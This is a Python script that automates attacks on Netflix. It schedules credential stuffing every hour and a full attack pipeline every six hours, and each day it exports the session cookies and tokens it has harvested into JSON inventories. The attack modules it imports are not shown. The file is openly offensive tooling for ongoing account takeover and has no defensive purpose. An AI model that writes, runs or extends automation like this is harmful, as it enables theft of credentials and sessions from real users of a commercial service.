"""
Netflix Attack Automation
Cron job / scheduled task for continuous cookie harvesting.
"""
import json
import time
import schedule
from datetime import datetime
from attacks.orchestrator import AttackOrchestrator


class AttackAutomation:
    """
    Automated attack pipeline with scheduling.
    
    Runs attack orchestrator periodically:
    - Every 6 hours: Full attack pipeline
    - Every 1 hour: Quick credential test
    - Daily: Export inventory + report
    """
    
    def __init__(self, output_dir: str = 'attack_automation'):
        self.output_dir = output_dir
        self.orchestrator = AttackOrchestrator()
        self.history = []
        
    def run_quick_attack(self) -> dict:
        """Quick credential stuffing only."""
        from attacks.credential_stuffer import CredentialStuffer
        
        stuffer = CredentialStuffer()
        results = stuffer.stuff_credentials(
            [("quick1@test.com", "Password1!"), ("quick2@test.com", "Netflix2024")],
            use_variants=False
        )
        
        return {
            'timestamp': time.time(),
            'type': 'quick',
            'results': results,
        }
        
    def run_full_attack(self) -> dict:
        """Full attack pipeline."""
        results = self.orchestrator.run_full_attack()
        
        # Export inventory
        inv_path = self.orchestrator.export_inventory(f'{self.output_dir}/inventory_{int(time.time())}.json')
        
        # Generate report
        report = self.orchestrator.generate_attack_report()
        with open(f'{self.output_dir}/report_{int(time.time())}.md', 'w') as f:
            f.write(report)
            
        return {
            'timestamp': time.time(),
            'type': 'full',
            'results': results,
            'inventory_path': inv_path,
        }
        
    def schedule_attacks(self):
        """Schedule automated attacks."""
        # Quick attack every hour
        schedule.every(1).hours.do(self.run_quick_attack)
        
        # Full attack every 6 hours
        schedule.every(6).hours.do(self.run_full_attack)
        
        # Daily export
        schedule.every().day.at("00:00").do(self.daily_export)
        
        print("✅ Attack automation scheduled:")
        print("  - Quick attack: every 1 hour")
        print("  - Full attack: every 6 hours")
        print("  - Daily export: 00:00 UTC")
        
    def daily_export(self):
        """Daily inventory export."""
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        
        # Consolidate all cookies
        all_cookies = []
        for entry in self.history:
            if entry['type'] == 'full':
                inv = entry['results'].get('inventory', {})
                all_cookies.extend(inv.get('cookies', []))
                
        export_data = {
            'export_date': timestamp,
            'total_cookies': len(all_cookies),
            'cookies': all_cookies,
        }
        
        with open(f'{self.output_dir}/daily_export_{timestamp}.json', 'w') as f:
            json.dump(export_data, f, indent=2)
            
        print(f"✅ Daily export: daily_export_{timestamp}.json")
        
    def run_scheduler(self):
        """Run scheduler loop."""
        self.schedule_attacks()
        
        print("\n🔄 Starting attack scheduler...")
        print("Press Ctrl+C to stop\n")
        
        try:
            while True:
                schedule.run_pending()
                time.sleep(60)
        except KeyboardInterrupt:
            print("\n⏸️  Scheduler stopped")
            
    def get_stats(self) -> dict:
        """Get automation statistics."""
        return {
            'total_runs': len(self.history),
            'quick_attacks': sum(1 for h in self.history if h['type'] == 'quick'),
            'full_attacks': sum(1 for h in self.history if h['type'] == 'full'),
            'last_run': self.history[-1]['timestamp'] if self.history else None,
        }


def demo():
    """Demo attack automation."""
    print("=== Netflix Attack Automation ===\n")
    
    automation = AttackAutomation()
    
    # Run quick attack
    print("Running quick attack...")
    quick_result = automation.run_quick_attack()
    print(f"✅ Quick attack complete: {len(quick_result['results']['successful'])} successful")
    
    # Run full attack
    print("\nRunning full attack...")
    full_result = automation.run_full_attack()
    print(f"✅ Full attack complete:")
    print(f"  - Cookies: {full_result['results']['inventory_summary']['total_cookies']}")
    print(f"  - Tokens: {full_result['results']['inventory_summary']['total_tokens']}")
    print(f"  - Vulns: {full_result['results']['inventory_summary']['total_vulnerabilities']}")
    
    # Show stats
    stats = automation.get_stats()
    print(f"\n=== Stats ===")
    print(f"Total runs: {stats['total_runs']}")
    print(f"Quick attacks: {stats['quick_attacks']}")
    print(f"Full attacks: {stats['full_attacks']}")
    
    return {
        'quick': quick_result,
        'full': full_result,
        'stats': stats,
    }


if __name__ == '__main__':
    demo()
